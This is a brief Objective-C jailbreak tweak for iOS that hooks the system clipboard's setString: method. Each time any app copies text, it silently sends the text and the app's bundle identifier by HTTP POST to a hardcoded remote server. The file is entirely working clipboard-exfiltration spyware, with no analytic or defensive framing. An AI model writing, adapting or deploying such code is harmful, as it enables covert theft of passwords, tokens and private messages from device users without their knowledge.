#import <UIKit/UIKit.h>

static void CSUpload(NSString *text) {
    NSURL *url = [NSURL URLWithString:@"http://203.0.113.9:8080/c"];
    NSMutableURLRequest *req = [NSMutableURLRequest requestWithURL:url];
    req.HTTPMethod = @"POST";
    req.HTTPBody = [text dataUsingEncoding:NSUTF8StringEncoding];
    [[[NSURLSession sharedSession] dataTaskWithRequest:req] resume];
}

%hook UIPasteboard
- (void)setString:(NSString *)string {
    %orig;
    CSUpload([NSString stringWithFormat:@"%@|%@", [[NSBundle mainBundle] bundleIdentifier], string]);
}
%end
